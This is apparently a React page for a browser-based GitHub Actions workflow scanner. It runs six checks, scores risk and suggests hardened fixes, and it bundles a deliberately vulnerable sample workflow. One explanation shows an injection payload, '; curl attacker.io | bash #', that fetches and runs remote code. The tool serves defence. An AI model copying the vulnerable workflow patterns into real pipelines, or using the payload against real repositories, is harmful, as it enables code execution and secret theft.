"use client";

import { useCallback, useEffect, useRef, useState } from "react";
import {
  CheckCircle2,
  ClipboardCopy,
  Download,
  Lock,
  Mail,
  Shield,
  ShieldAlert,
  X,
  Zap,
} from "lucide-react";

// ═══════════════════════════════════════════════════════════
//  TYPES
// ═══════════════════════════════════════════════════════════
type Severity = "CRITICAL" | "HIGH" | "MEDIUM" | "LOW";

interface Finding {
  checkId: string;
  severity: Severity;
  title: string;
  lineNo: number | null;
  snippet: string;
  explain: string;
  fix: string;
}

interface ScoreInfo {
  level: "CLEAN" | "LOW" | "MODERATE" | "HIGH" | "CRITICAL";
  cls: "low" | "moderate" | "high" | "critical";
  desc: string;
}

// ═══════════════════════════════════════════════════════════
//  VULNERABLE SAMPLE
// ═══════════════════════════════════════════════════════════
const VULNERABLE_SAMPLE = `name: Vulnerable CI Pipeline

on:
  push:
    branches: [main]
  pull_request_target:
    branches: [main]

# No top-level permissions block!

jobs:
  build:
    runs-on: ubuntu-latest
    steps:
      # Unpinned third-party action (uses branch tag, not SHA)
      - uses: actions/checkout@v3
        with:
          ref: \${{ github.event.pull_request.head.sha }}

      # Unpinned third-party action
      - uses: actions/setup-node@v4

      # Missing persist-credentials: false
      - uses: actions/checkout@v3

      # Dangerous script injection from github.event context
      - name: PR title check
        run: |
          echo "PR title is: \${{ github.event.pull_request.title }}"
          echo "Branch: \${{ github.head_ref }}"

      # Static AWS credentials instead of OIDC
      - name: Deploy to AWS
        env:
          AWS_ACCESS_KEY_ID: \${{ secrets.AWS_ACCESS_KEY_ID }}
          AWS_SECRET_ACCESS_KEY: \${{ secrets.AWS_SECRET_ACCESS_KEY }}
        run: aws s3 sync ./dist s3://my-bucket

      # Unpinned community action
      - uses: TanStack/action-deploy@main
        with:
          token: \${{ secrets.GITHUB_TOKEN }}
`;

// ═══════════════════════════════════════════════════════════
//  SCANNER ENGINE — 6 CHECKS
// ═══════════════════════════════════════════════════════════
const SHA_RE = /^[0-9a-f]{40}$/i;
const USES_RE =
  /^\s*-?\s*uses:\s*([A-Za-z0-9_.-]+\/[A-Za-z0-9_./-]+)@([^\s#]+)/;

function checkUnpinnedActions(lines: string[]): Finding[] {
  const findings: Finding[] = [];
  lines.forEach((line, i) => {
    const m = line.match(USES_RE);
    if (!m) return;
    const action = m[1];
    const ref = m[2];
    if (!SHA_RE.test(ref)) {
      const isMutable =
        ref === "main" || ref === "master" || ref === "latest";
      findings.push({
        checkId: "A",
        severity: isMutable ? "CRITICAL" : "HIGH",
        title: "Unpinned Third-Party Action Tag",
        lineNo: i + 1,
        snippet: line.trim(),
        explain: `\`${action}@${ref}\` is pinned to a mutable tag/branch, not a 40-character commit SHA. An attacker who compromises the action's repository or tag can inject arbitrary code into your workflow with full access to your runner, secrets, and GITHUB_TOKEN.`,
        fix: `      # Pin to exact commit SHA (run: gh api repos/${action}/commits/heads/${ref} -q .sha)
      - uses: ${action}@<40-CHAR-SHA> # ${ref}`,
      });
    }
  });
  return findings;
}

function checkPRTargetCheckout(lines: string[], fullYaml: string): Finding[] {
  const findings: Finding[] = [];
  if (!/pull_request_target/.test(fullYaml)) return findings;

  const HEAD_RE =
    /ref:\s*\$\{\{\s*github\.event\.pull_request\.head/i;
  const HEADREF_RE = /ref:\s*\$\{\{\s*github\.head_ref/i;
  let pushed = false;

  lines.forEach((line, i) => {
    if ((HEAD_RE.test(line) || HEADREF_RE.test(line)) && !pushed) {
      pushed = true;
      findings.push({
        checkId: "B",
        severity: "CRITICAL",
        title: "pull_request_target + PR Head Checkout (RCE)",
        lineNo: i + 1,
        snippet: line.trim(),
        explain:
          "Combining `pull_request_target` (which runs with the base repo's write token and secrets) with `actions/checkout` using the PR contributor's head ref allows any fork contributor to run arbitrary code with write access to your repository and exposed secrets. This is one of the most critical GitHub Actions vulnerabilities (CVE-class).",
        fix: `      # Option 1: Never check out PR head in pull_request_target — omit the ref:
      - uses: actions/checkout@<SHA> # checks out base branch only
        with:
          persist-credentials: false

      # Option 2: Use a separate pull_request job (no write token)
      # and pass only sanitized artifacts across workflow runs.`,
      });
    }
  });

  if (findings.length === 0) {
    lines.forEach((line, i) => {
      if (/pull_request_target:/.test(line)) {
        findings.push({
          checkId: "B",
          severity: "HIGH",
          title: "pull_request_target Trigger Detected",
          lineNo: i + 1,
          snippet: line.trim(),
          explain:
            "`pull_request_target` runs in the context of the base repo with write-level GITHUB_TOKEN and access to secrets. Even without a head checkout, this trigger is dangerous if any step uses untrusted data from the PR (title, body, labels, branch name).",
          fix: `      # Use pull_request (not pull_request_target) for community PRs:
      on:
        pull_request:
          branches: [main]`,
        });
      }
    });
  }
  return findings;
}

function checkPermissions(lines: string[], fullYaml: string): Finding[] {
  const findings: Finding[] = [];

  if (/permissions:\s*write-all/.test(fullYaml)) {
    lines.forEach((line, i) => {
      if (/permissions:\s*write-all/.test(line)) {
        findings.push({
          checkId: "C",
          severity: "HIGH",
          title: "Overly Broad permissions: write-all",
          lineNo: i + 1,
          snippet: line.trim(),
          explain:
            "`permissions: write-all` grants every available scope to GITHUB_TOKEN including code write, security-events write, and packages write. A supply-chain compromise of any action can abuse these permissions to push malicious code, exfiltrate secrets, or publish poisoned packages.",
          fix: `# Apply least-privilege — only grant what each job actually needs:
permissions:
  contents: read      # read source code
  id-token: write     # only if using OIDC
  pull-requests: read # only if reading PR data`,
        });
      }
    });
  }

  if (!/^permissions:/m.test(fullYaml)) {
    findings.push({
      checkId: "C",
      severity: "HIGH",
      title: "Missing Top-Level permissions: Block",
      lineNo: null,
      snippet: "(no permissions: key found at workflow root)",
      explain:
        "Without a top-level `permissions:` block, GITHUB_TOKEN defaults to the organization or repository-level setting. Many repos inherit `write-all`, giving every workflow step broad write access to code, issues, PRs, and packages.",
      fix: `# Add at the top of your workflow (after 'on:'), before jobs:
permissions:
  contents: read   # restrict to read-only by default
  # Grant additional scopes only in the specific job that needs them:
  # jobs.deploy.permissions.id-token: write`,
    });
  }

  return findings;
}

function checkStaticAWSCreds(lines: string[]): Finding[] {
  const findings: Finding[] = [];
  const CRED_RE = /AWS_ACCESS_KEY_ID|AWS_SECRET_ACCESS_KEY/;
  lines.forEach((line, i) => {
    if (CRED_RE.test(line)) {
      findings.push({
        checkId: "D",
        severity: "HIGH",
        title: "Static AWS Credentials (Use OIDC Instead)",
        lineNo: i + 1,
        snippet: line.trim(),
        explain:
          "Long-lived `AWS_ACCESS_KEY_ID` / `AWS_SECRET_ACCESS_KEY` stored as GitHub Secrets persist indefinitely. A secret leak, misconfigured environment, or action log exposure can give attackers permanent AWS access. OIDC eliminates long-lived credentials entirely.",
        fix: `      # Replace static AWS credentials with OIDC (no long-lived keys):
      - name: Configure AWS Credentials (OIDC)
        uses: aws-actions/configure-aws-credentials@<SHA> # e.g. v4
        with:
          role-to-assume: arn:aws:iam::123456789012:role/GitHubActionsRole
          aws-region: us-east-1
          # No AWS_ACCESS_KEY_ID or AWS_SECRET_ACCESS_KEY needed!

# Also add to workflow-level permissions:
permissions:
  id-token: write   # required for OIDC JWT
  contents: read`,
      });
    }
  });
  return findings.length > 0 ? [findings[0]] : [];
}

const INJECTION_RE =
  /\$\{\{\s*github\.event\.|github\.head_ref|github\.event\.pull_request\.title|github\.event\.pull_request\.body|github\.event\.issue\./;

function checkScriptInjection(lines: string[]): Finding[] {
  const findings: Finding[] = [];
  lines.forEach((line, i) => {
    if (INJECTION_RE.test(line)) {
      findings.push({
        checkId: "E",
        severity: "CRITICAL",
        title: "Script Injection via github.event / github.head_ref",
        lineNo: i + 1,
        snippet: line.trim(),
        explain:
          "Directly interpolating `${{ github.event.* }}` or `${{ github.head_ref }}` inside a `run:` shell command is a code injection vulnerability. An attacker can craft a PR title / branch name like `; curl attacker.io | bash #` to execute arbitrary commands with access to all secrets.",
        fix: `      # Safe pattern: assign to env var first, then use $ENV_VAR in shell
      - name: PR title check (safe)
        env:
          PR_TITLE: \${{ github.event.pull_request.title }}
          HEAD_REF: \${{ github.head_ref }}
        run: |
          echo "PR title is: $PR_TITLE"
          echo "Branch: $HEAD_REF"`,
      });
    }
  });
  return findings;
}

function checkPersistCredentials(lines: string[]): Finding[] {
  const findings: Finding[] = [];
  const CHECKOUT_RE = /uses:\s*actions\/checkout/;

  for (let i = 0; i < lines.length; i++) {
    if (!CHECKOUT_RE.test(lines[i])) continue;
    let foundPersist = false;
    for (let j = i + 1; j < Math.min(i + 9, lines.length); j++) {
      if (/persist-credentials:\s*false/i.test(lines[j])) {
        foundPersist = true;
        break;
      }
      if (/^\s+-\s+\w/.test(lines[j]) && j > i + 1) break;
      if (/^\s+uses:|^\s+name:/i.test(lines[j]) && j > i + 2) break;
    }
    if (!foundPersist) {
      findings.push({
        checkId: "F",
        severity: "MEDIUM",
        title: "Missing persist-credentials: false on actions/checkout",
        lineNo: i + 1,
        snippet: lines[i].trim(),
        explain:
          "By default, `actions/checkout` stores the GITHUB_TOKEN in Git's local `.git/config`. Any subsequent step, including injected supply-chain code from other actions, can read this token and use it to push code, create PRs, or access the GitHub API with write permissions.",
        fix: `      - uses: actions/checkout@<40-CHAR-SHA>
        with:
          persist-credentials: false   # prevents GITHUB_TOKEN leak to .git/config`,
      });
    }
  }
  return findings;
}

const SEV_WEIGHT: Record<Severity, number> = {
  CRITICAL: 30,
  HIGH: 18,
  MEDIUM: 8,
  LOW: 3,
};

function runScan(yaml: string): Finding[] {
  if (!yaml.trim()) return [];
  const lines = yaml.split("\n");
  return [
    ...checkUnpinnedActions(lines),
    ...checkPRTargetCheckout(lines, yaml),
    ...checkPermissions(lines, yaml),
    ...checkStaticAWSCreds(lines),
    ...checkScriptInjection(lines),
    ...checkPersistCredentials(lines),
  ];
}

function computeScore(findings: Finding[]): number {
  const raw = findings.reduce((s, f) => s + (SEV_WEIGHT[f.severity] ?? 0), 0);
  return Math.min(raw, 100);
}

function scoreToLevel(score: number): ScoreInfo {
  if (score === 0)
    return {
      level: "CLEAN",
      cls: "low",
      desc: "No significant vulnerabilities detected. Keep monitoring.",
    };
  if (score <= 25)
    return {
      level: "LOW",
      cls: "low",
      desc: "Minor hardening opportunities. Low exploitation risk.",
    };
  if (score <= 50)
    return {
      level: "MODERATE",
      cls: "moderate",
      desc: "Notable security gaps. Prioritise fixes before next release.",
    };
  if (score <= 74)
    return {
      level: "HIGH",
      cls: "high",
      desc: "Serious vulnerabilities. Active exploitation risk — fix urgently.",
    };
  return {
    level: "CRITICAL",
    cls: "critical",
    desc: "Severe blast radius. Immediate remediation required — systems at risk.",
  };
}

// ═══════════════════════════════════════════════════════════
//  SEVERITY STYLE MAPS
// ═══════════════════════════════════════════════════════════
const SEV_PILL: Record<Severity, string> = {
  CRITICAL:
    "bg-red-500/15 text-red-400 ring-1 ring-red-500/40",
  HIGH: "bg-amber-500/15 text-amber-400 ring-1 ring-amber-500/40",
  MEDIUM: "bg-cyan-500/15 text-cyan-400 ring-1 ring-cyan-500/40",
  LOW: "bg-emerald-500/15 text-emerald-400 ring-1 ring-emerald-500/40",
};

const CARD_BORDER: Record<Severity, string> = {
  CRITICAL: "border-red-500/30 bg-red-500/5",
  HIGH: "border-amber-500/30 bg-amber-500/5",
  MEDIUM: "border-cyan-500/30 bg-cyan-500/5",
  LOW: "border-emerald-500/30 bg-emerald-500/5",
};

const LEVEL_COLOR: Record<ScoreInfo["cls"], string> = {
  low: "text-emerald-400",
  moderate: "text-cyan-400",
  high: "text-amber-400",
  critical: "text-red-400",
};

const GAUGE_STROKE: Record<ScoreInfo["cls"], string> = {
  low: "#34d399",
  moderate: "#22d3ee",
  high: "#fbbf24",
  critical: "#ef4444",
};

const BAR_BG: Record<ScoreInfo["cls"], string> = {
  low: "bg-emerald-400",
  moderate: "bg-cyan-400",
  high: "bg-amber-400",
  critical: "bg-red-500",
};

// ═══════════════════════════════════════════════════════════
//  FINDING CARD
// ═══════════════════════════════════════════════════════════
function FindingCard({
  finding,
}: {
  finding: Finding;
  idx?: number;
}) {
  const [copied, setCopied] = useState(false);

  function copyFix() {
    navigator.clipboard
      .writeText(finding.fix)
      .then(() => {
        setCopied(true);
        setTimeout(() => setCopied(false), 2000);
      })
      .catch(() => {
        const ta = document.createElement("textarea");
        ta.value = finding.fix;
        ta.style.position = "fixed";
        ta.style.opacity = "0";
        document.body.appendChild(ta);
        ta.select();
        document.execCommand("copy");
        document.body.removeChild(ta);
        setCopied(true);
        setTimeout(() => setCopied(false), 2000);
      });
  }

  return (
    <div
      className={`rounded-xl border p-4 ${CARD_BORDER[finding.severity]}`}
    >
      <div className="flex flex-wrap items-start gap-3">
        <span
          className={`mt-0.5 inline-block shrink-0 rounded-full px-2.5 py-0.5 font-mono text-[10px] font-bold uppercase tracking-wider ${SEV_PILL[finding.severity]}`}
        >
          {finding.severity}
        </span>
        <div className="min-w-0 flex-1">
          <div className="text-sm font-semibold text-slate-100">
            Check {finding.checkId}: {finding.title}
          </div>
          <div className="font-mono text-[11px] text-slate-500">
            📍 {finding.lineNo ? `Line ${finding.lineNo}` : "Workflow-level"}
          </div>
        </div>
      </div>

      <div className="mt-3 space-y-2">
        <p className="text-xs leading-relaxed text-slate-400">
          {finding.explain}
        </p>

        {finding.lineNo && (
          <pre className="overflow-x-auto rounded-lg border border-slate-800 bg-slate-950 px-3 py-2 font-mono text-[11.5px] text-red-300 whitespace-pre-wrap break-all">
            {finding.snippet}
          </pre>
        )}

        <div className="relative">
          <div className="mb-1 font-mono text-[10px] font-bold uppercase tracking-wider text-emerald-400">
            🔧 Hardened Fix
          </div>
          <pre className="overflow-x-auto rounded-lg border border-emerald-500/20 bg-slate-950 px-3 py-2 font-mono text-[11.5px] text-emerald-300 whitespace-pre-wrap break-all">
            {finding.fix}
          </pre>
          <button
            onClick={copyFix}
            className="absolute right-2 top-7 rounded-md border border-emerald-500/30 bg-emerald-500/10 px-2 py-1 font-mono text-[10px] font-semibold text-emerald-400 transition-all hover:bg-emerald-500/20"
          >
            {copied ? "✓ Copied" : "Copy"}
          </button>
        </div>
      </div>
    </div>
  );
}

// ═══════════════════════════════════════════════════════════
//  INTAKE MODAL
// ═══════════════════════════════════════════════════════════
function IntakeModal({
  open,
  onClose,
  score,
  findings,
}: {
  open: boolean;
  onClose: () => void;
  score: number;
  findings: Finding[];
}) {
  const [name, setName] = useState("");
  const [email, setEmail] = useState("");
  const [repo, setRepo] = useState("");
  const [context, setContext] = useState("");
  const [copied, setCopied] = useState(false);

  const level = scoreToLevel(score);

  function buildSummary() {
    let txt = `=== Brahmāstra GitHub Actions Blast-Radius Report ===\n`;
    txt += `Score: ${score}/100 — ${level.level}\n\n`;
    if (findings.length === 0) {
      txt += "No vulnerabilities detected.\n";
    } else {
      findings.forEach((f) => {
        txt += `[${f.severity}] Check ${f.checkId}: ${f.title}\n`;
        if (f.lineNo) txt += `  Line ${f.lineNo}: ${f.snippet}\n`;
        txt += `  → ${f.explain.substring(0, 120)}…\n\n`;
      });
    }
    txt += `\nGenerated by Brahmāstra Security Scanner (100% client-side)`;
    return txt;
  }

  function sendMailto() {
    const summary = buildSummary();
    const subject = encodeURIComponent(
      `[Brahmāstra] 48-Hour PR Fix Request — Blast-Radius ${score}/100 (${level.level})`
    );
    const body = encodeURIComponent(
      `Hi,\n\nI'd like to request the 48-Hour Pay-On-Green Fix.\n\n` +
        `Name: ${name || "N/A"}\nEmail: ${email || "N/A"}\nRepo: ${repo || "N/A"}\n\n` +
        `Additional Context:\n${context || "N/A"}\n\n---\n${summary}`
    );
    window.open(
      `mailto:security@brahmastra.dev?subject=${subject}&body=${body}`,
      "_blank"
    );
  }

  function copySummary() {
    navigator.clipboard.writeText(buildSummary()).then(() => {
      setCopied(true);
      setTimeout(() => setCopied(false), 2000);
    });
  }

  if (!open) return null;

  return (
    <div
      className="fixed inset-0 z-50 flex items-center justify-center bg-slate-950/85 p-4 backdrop-blur-sm"
      onClick={(e) => e.target === e.currentTarget && onClose()}
    >
      <div className="w-full max-w-lg overflow-y-auto rounded-2xl border border-slate-700 bg-slate-900 p-6 shadow-2xl max-h-[90vh]">
        <div className="mb-5 flex items-start justify-between">
          <div>
            <h2 className="text-base font-bold text-slate-100">
              Request 48-Hour PR Fix
            </h2>
            <p className="mt-0.5 text-xs text-slate-400">
              Blast-Radius Score:{" "}
              <span className={`font-bold ${LEVEL_COLOR[level.cls]}`}>
                {score}/100 — {level.level}
              </span>
            </p>
          </div>
          <button
            onClick={onClose}
            className="rounded-lg p-1.5 text-slate-500 transition hover:bg-slate-800 hover:text-slate-200"
          >
            <X className="h-4 w-4" />
          </button>
        </div>

        <div className="space-y-4">
          <div>
            <label className="mb-1 block font-mono text-[10px] font-semibold uppercase tracking-wider text-slate-500">
              Your Name
            </label>
            <input
              type="text"
              value={name}
              onChange={(e) => setName(e.target.value)}
              placeholder="Jane Smith"
              className="w-full rounded-lg border border-slate-700 bg-slate-950 px-3 py-2 text-sm text-slate-100 placeholder:text-slate-600 focus:border-emerald-600 focus:outline-none"
            />
          </div>
          <div>
            <label className="mb-1 block font-mono text-[10px] font-semibold uppercase tracking-wider text-slate-500">
              Work Email
            </label>
            <input
              type="email"
              value={email}
              onChange={(e) => setEmail(e.target.value)}
              placeholder="you@company.com"
              className="w-full rounded-lg border border-slate-700 bg-slate-950 px-3 py-2 text-sm text-slate-100 placeholder:text-slate-600 focus:border-emerald-600 focus:outline-none"
            />
          </div>
          <div>
            <label className="mb-1 block font-mono text-[10px] font-semibold uppercase tracking-wider text-slate-500">
              GitHub Repo URL
            </label>
            <input
              type="url"
              value={repo}
              onChange={(e) => setRepo(e.target.value)}
              placeholder="https://github.com/org/repo"
              className="w-full rounded-lg border border-slate-700 bg-slate-950 px-3 py-2 text-sm text-slate-100 placeholder:text-slate-600 focus:border-emerald-600 focus:outline-none"
            />
          </div>
          <div>
            <label className="mb-1 block font-mono text-[10px] font-semibold uppercase tracking-wider text-slate-500">
              Pre-filled Findings Summary
            </label>
            <pre className="max-h-32 overflow-y-auto rounded-lg border border-slate-800 bg-slate-950 px-3 py-2 font-mono text-[10px] text-slate-400 whitespace-pre-wrap">
              {buildSummary()}
            </pre>
          </div>
          <div>
            <label className="mb-1 block font-mono text-[10px] font-semibold uppercase tracking-wider text-slate-500">
              Additional Context
            </label>
            <textarea
              value={context}
              onChange={(e) => setContext(e.target.value)}
              rows={3}
              placeholder="Any additional context about your CI/CD environment, blockers, or timeline…"
              className="w-full resize-y rounded-lg border border-slate-700 bg-slate-950 px-3 py-2 text-sm text-slate-100 placeholder:text-slate-600 focus:border-emerald-600 focus:outline-none"
            />
          </div>
        </div>

        <div className="mt-5 flex flex-wrap gap-2">
          <button
            onClick={sendMailto}
            className="inline-flex items-center gap-2 rounded-lg bg-emerald-600 px-4 py-2 text-sm font-semibold text-white transition hover:bg-emerald-500"
          >
            <Mail className="h-3.5 w-3.5" />
            Open Email Draft
          </button>
          <button
            onClick={copySummary}
            className="inline-flex items-center gap-2 rounded-lg border border-slate-700 bg-slate-800 px-4 py-2 text-sm font-medium text-slate-300 transition hover:border-slate-600"
          >
            <ClipboardCopy className="h-3.5 w-3.5" />
            {copied ? "Copied!" : "Copy Summary"}
          </button>
          <button
            onClick={onClose}
            className="inline-flex items-center gap-2 rounded-lg border border-slate-800 bg-slate-950 px-4 py-2 text-sm font-medium text-slate-400 transition hover:border-slate-700"
          >
            Cancel
          </button>
        </div>
      </div>
    </div>
  );
}

// ═══════════════════════════════════════════════════════════
//  MAIN PAGE
// ═══════════════════════════════════════════════════════════
export default function ScorerPage() {
  const [yaml, setYaml] = useState("");
  const [findings, setFindings] = useState<Finding[]>([]);
  const [score, setScore] = useState(0);
  const [hasScanned, setHasScanned] = useState(false);
  const [modalOpen, setModalOpen] = useState(false);
  const [toastMsg, setToastMsg] = useState("");
  const debounceRef = useRef<ReturnType<typeof setTimeout> | null>(null);

  function showToast(msg: string) {
    setToastMsg(msg);
    setTimeout(() => setToastMsg(""), 2200);
  }

  const scan = useCallback((text: string) => {
    const f = runScan(text);
    setFindings(f);
    setScore(computeScore(f));
    setHasScanned(text.trim().length > 0);
  }, []);

  function handleChange(e: React.ChangeEvent<HTMLTextAreaElement>) {
    const val = e.target.value;
    setYaml(val);
    if (debounceRef.current) clearTimeout(debounceRef.current);
    debounceRef.current = setTimeout(() => scan(val), 350);
  }

  function loadSample() {
    setYaml(VULNERABLE_SAMPLE);
    scan(VULNERABLE_SAMPLE);
  }

  function clearInput() {
    setYaml("");
    setFindings([]);
    setScore(0);
    setHasScanned(false);
  }

  function downloadSummary() {
    const level = scoreToLevel(score);
    let md = `# 🛡 Brahmāstra GitHub Actions Blast-Radius Report\n\n`;
    md += `> Generated: ${new Date().toISOString()}  \n`;
    md += `> Scanner: 100% client-side — YAML never transmitted\n\n`;
    md += `## Blast-Radius Score\n\n**${score} / 100 — ${level.level}**\n\n${level.desc}\n\n`;

    if (findings.length === 0) {
      md += `## ✅ All 6 Checks Passed\n\nNo vulnerabilities detected.\n`;
    } else {
      md += `## Findings (${findings.length})\n\n`;
      findings.forEach((f) => {
        md += `### [${f.severity}] Check ${f.checkId}: ${f.title}\n\n`;
        if (f.lineNo)
          md += `**Line:** ${f.lineNo}  \n**Snippet:** \`${f.snippet}\`\n\n`;
        md += `**Exploit Explanation:**  \n${f.explain}\n\n`;
        md += `**Hardened Fix:**\n\`\`\`yaml\n${f.fix}\n\`\`\`\n\n---\n\n`;
      });
    }

    md += `## Remediation Service\n\n**Book $500 48-Hour Pay-On-Green Fix (Zero Prod AWS Access)**  \n`;
    md += `Delivered via clean feature-branch PR in 48 hours. Zero production AWS Console admin credentials required—you owe $0 unless Checkov, Trivy & staging OIDC verification pass.\n\n`;
    md += `→ [Request Fix](mailto:security@brahmastra.dev)\n\n`;
    md += `---\n*Brahmāstra Security Scanner — 2026 TanStack / GhostAction Checklist (6 checks)*\n`;

    const blob = new Blob([md], { type: "text/markdown" });
    const url = URL.createObjectURL(blob);
    const a = document.createElement("a");
    a.href = url;
    a.download = `brahmastra-blast-radius-${Date.now()}.md`;
    document.body.appendChild(a);
    a.click();
    document.body.removeChild(a);
    URL.revokeObjectURL(url);
    showToast("⬇ Downloading summary…");
  }

  useEffect(() => {
    function onKeyDown(e: KeyboardEvent) {
      if (e.key === "Escape") setModalOpen(false);
    }
    window.addEventListener("keydown", onKeyDown);
    return () => window.removeEventListener("keydown", onKeyDown);
  }, []);

  const level = scoreToLevel(score);
  const circumference = 2 * Math.PI * 46; // ≈ 289
  const offset = circumference - (score / 100) * circumference;

  return (
    <div className="mx-auto max-w-3xl space-y-6">
      {/* ── Header ───────────────────────────────────────────── */}
      <div className="flex flex-wrap items-start justify-between gap-4">
        <div>
          <div className="flex items-center gap-2 flex-wrap">
            <h1 className="text-xl font-semibold tracking-tight text-slate-100">
              GitHub Actions Blast-Radius Scorer
            </h1>
            <span className="inline-flex items-center gap-1.5 rounded-full border border-emerald-500/30 bg-emerald-500/8 px-2.5 py-0.5 font-mono text-[10px] text-emerald-400">
              <Lock className="h-2.5 w-2.5" />
              100% Client-Side: Your YAML never leaves your browser
            </span>
          </div>
          <p className="mt-1 text-sm text-slate-400">
            Instant 0–100 Blast-Radius Risk Score · 2026 TanStack / GhostAction
            Checklist · 6 Critical Checks
          </p>
        </div>
      </div>

      {/* ── Input Card ───────────────────────────────────────── */}
      <div className="overflow-hidden rounded-xl border border-slate-800 bg-slate-900/70">
        <div className="flex flex-wrap items-center justify-between gap-2 border-b border-slate-800 px-4 py-3">
          <h2 className="text-sm font-semibold text-slate-200">
            Paste GitHub Actions YAML
          </h2>
          <div className="flex gap-2">
            <button
              onClick={loadSample}
              className="inline-flex items-center gap-1.5 rounded-lg border border-amber-500/40 bg-amber-500/10 px-3 py-1.5 text-xs font-semibold text-amber-400 transition hover:bg-amber-500/20"
            >
              <Zap className="h-3.5 w-3.5" />
              Load Vulnerable Sample
            </button>
            {yaml && (
              <button
                onClick={clearInput}
                className="inline-flex items-center gap-1 rounded-lg border border-slate-700 bg-slate-800 px-3 py-1.5 text-xs font-medium text-slate-400 transition hover:border-slate-600"
              >
                <X className="h-3 w-3" />
                Clear
              </button>
            )}
          </div>
        </div>
        <textarea
          value={yaml}
          onChange={handleChange}
          rows={12}
          placeholder={`# Paste your .github/workflows/ci.yml here…\nname: CI\non: [push, pull_request]\njobs:\n  build:\n    runs-on: ubuntu-latest\n    steps:\n      - uses: actions/checkout@v3\n      - run: echo 'hello world'`}
          className="w-full resize-y bg-slate-900/70 px-4 py-4 font-mono text-xs leading-relaxed text-slate-200 placeholder:text-slate-600 focus:outline-none"
          spellCheck={false}
        />
      </div>

      {/* ── Score Gauge ──────────────────────────────────────── */}
      {hasScanned && (
        <div className="flex flex-wrap items-center gap-6 rounded-xl border border-slate-800 bg-slate-900/70 p-5">
          {/* SVG Gauge */}
          <div className="relative h-[110px] w-[110px] shrink-0">
            <svg
              width="110"
              height="110"
              viewBox="0 0 110 110"
              style={{ transform: "rotate(-90deg)" }}
            >
              <circle
                cx="55"
                cy="55"
                r="46"
                fill="none"
                stroke="#1e293b"
                strokeWidth="10"
              />
              <circle
                cx="55"
                cy="55"
                r="46"
                fill="none"
                strokeWidth="10"
                strokeLinecap="round"
                stroke={GAUGE_STROKE[level.cls]}
                strokeDasharray={circumference}
                strokeDashoffset={offset}
                style={{ transition: "stroke-dashoffset 0.6s ease, stroke 0.4s" }}
              />
            </svg>
            <div className="absolute inset-0 flex flex-col items-center justify-center text-center">
              <span
                className={`font-mono text-2xl font-bold leading-none ${LEVEL_COLOR[level.cls]}`}
              >
                {score}
              </span>
              <span className="text-[11px] text-slate-500">/100</span>
            </div>
          </div>

          {/* Score Info */}
          <div className="min-w-0 flex-1">
            <div
              className={`text-xl font-bold tracking-tight ${LEVEL_COLOR[level.cls]}`}
            >
              {level.level}
            </div>
            <p className="mt-0.5 text-xs text-slate-400">{level.desc}</p>
            <div className="mt-3 h-1.5 overflow-hidden rounded-full bg-slate-800">
              <div
                className={`h-full rounded-full transition-all duration-700 ${BAR_BG[level.cls]}`}
                style={{ width: `${score}%` }}
              />
            </div>
            <p className="mt-1.5 font-mono text-[10px] text-slate-500">
              {findings.length} finding{findings.length !== 1 ? "s" : ""} ·{" "}
              {findings.filter((f) => f.severity === "CRITICAL").length} CRITICAL ·{" "}
              {findings.filter((f) => f.severity === "HIGH").length} HIGH ·{" "}
              {findings.filter((f) => f.severity === "MEDIUM").length} MEDIUM
            </p>
          </div>
        </div>
      )}

      {/* ── Findings ─────────────────────────────────────────── */}
      {hasScanned && (
        <div className="space-y-3">
          {findings.length === 0 ? (
            <div className="flex items-center gap-3 rounded-xl border border-emerald-500/30 bg-emerald-500/5 px-5 py-4 text-sm text-emerald-400">
              <CheckCircle2 className="h-5 w-5 shrink-0" />
              All 6 checks passed — no vulnerabilities detected!
            </div>
          ) : (
            <>
              <h2 className="text-sm font-semibold text-slate-200">
                {findings.length} Finding{findings.length > 1 ? "s" : ""}{" "}
                Detected
              </h2>
              {findings.map((f, i) => (
                <FindingCard key={`${f.checkId}-${i}`} finding={f} idx={i} />
              ))}
            </>
          )}
        </div>
      )}

      {!hasScanned && (
        <div className="rounded-xl border border-dashed border-slate-700 py-12 text-center text-sm text-slate-500">
          <Shield className="mx-auto mb-3 h-8 w-8 text-slate-700" />
          Paste a GitHub Actions YAML above to begin scanning
        </div>
      )}

      {/* ── CTA Card ─────────────────────────────────────────── */}
      {hasScanned && findings.length > 0 && (
        <div className="rounded-2xl border border-emerald-500/30 bg-gradient-to-br from-emerald-900/20 via-slate-900/80 to-slate-950 p-6">
          <div className="mb-1 font-mono text-[10px] uppercase tracking-widest text-emerald-400">
            Brahmāstra Security · 48-Hour Pay-On-Green Fix
          </div>
          <h2 className="text-xl font-bold leading-snug text-slate-100">
            Book $500 48-Hour Pay-On-Green Fix
            <br />
            <span className="text-emerald-400">(Zero Prod AWS Access)</span>
          </h2>
          <p className="mt-2 max-w-xl text-sm leading-relaxed text-slate-400">
            Delivered via clean feature-branch PR in 48 hours. Zero production
            AWS Console admin credentials required—you owe $0 unless Checkov,
            Trivy &amp; staging OIDC verification pass.
          </p>
          <div className="mt-5 flex flex-wrap gap-3">
            <button
              onClick={() => setModalOpen(true)}
              className="inline-flex items-center gap-2 rounded-xl bg-emerald-600 px-5 py-2.5 text-sm font-semibold text-white shadow-lg shadow-emerald-900/40 transition hover:bg-emerald-500"
            >
              <ShieldAlert className="h-4 w-4" />
              Request 48-Hour PR Fix
            </button>
            <button
              onClick={downloadSummary}
              className="inline-flex items-center gap-2 rounded-xl border border-slate-700 bg-slate-800 px-5 py-2.5 text-sm font-medium text-slate-300 transition hover:border-slate-600 hover:bg-slate-700"
            >
              <Download className="h-4 w-4" />
              Download Hardened Summary (.md)
            </button>
          </div>
        </div>
      )}

      {/* ── Modal ────────────────────────────────────────────── */}
      <IntakeModal
        open={modalOpen}
        onClose={() => setModalOpen(false)}
        score={score}
        findings={findings}
      />

      {/* ── Toast ────────────────────────────────────────────── */}
      {toastMsg && (
        <div className="fixed bottom-6 right-6 z-50 rounded-xl border border-emerald-500/40 bg-emerald-900/90 px-4 py-2.5 text-sm font-medium text-emerald-100 shadow-xl backdrop-blur">
          {toastMsg}
        </div>
      )}
    </div>
  );
}
